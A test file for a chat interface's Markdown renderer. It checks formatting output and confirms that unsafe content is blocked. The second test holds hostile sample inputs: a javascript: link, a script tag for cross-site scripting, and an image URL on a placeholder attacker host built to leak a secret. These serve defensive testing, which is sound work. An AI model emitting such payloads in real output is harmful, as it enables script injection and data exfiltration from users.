import { render, screen } from '@testing-library/react';
import { describe, expect, it } from 'vitest';
import { MarkdownMessage } from '../MarkdownMessage';

describe('MarkdownMessage', () => {
  it('renders GFM lists, bold text, inline code, and tables', () => {
    const md = [
      '### IT Security Rules',
      '',
      '- Passwords must be **14 characters** long.',
      '- Enable `MFA` on all systems.',
      '',
      '| Control | Requirement |',
      '| --- | --- |',
      '| VPN | Public networks |',
    ].join('\n');

    const { container } = render(<MarkdownMessage content={md} />);

    expect(
      screen.getByRole('heading', { name: 'IT Security Rules' })
    ).toBeInTheDocument();
    expect(screen.getByText('14 characters').tagName).toBe('STRONG');
    expect(screen.getByText('MFA').tagName).toBe('CODE');
    expect(screen.getByRole('table')).toBeInTheDocument();
    expect(container.querySelector('.chat-markdown-table-wrap')).not.toBeNull();
    expect(screen.getByText('Public networks')).toBeInTheDocument();
  });

  it('blocks unsafe javascript links, raw HTML, and external images', () => {
    const unsafeMd = [
      '[Click me](javascript:alert(1))',
      '![leak](https://evil.example.com/steal?secret=1)',
      '<script>window.__xss=true</script>',
      '[Safe Docs](https://docs.example.com/policy)',
    ].join('\n\n');

    const { container } = render(<MarkdownMessage content={unsafeMd} />);

    expect(container.querySelector('img')).toBeNull();
    expect(container.querySelector('script')).toBeNull();
    expect(screen.getByText('[Image: leak]')).toBeInTheDocument();
    expect(screen.getByText('Click me').tagName).toBe('SPAN');

    const safeLink = screen.getByRole('link', { name: 'Safe Docs' });
    expect(safeLink).toHaveAttribute('href', 'https://docs.example.com/policy');
    expect(safeLink).toHaveAttribute('rel', 'noopener noreferrer');
  });
});
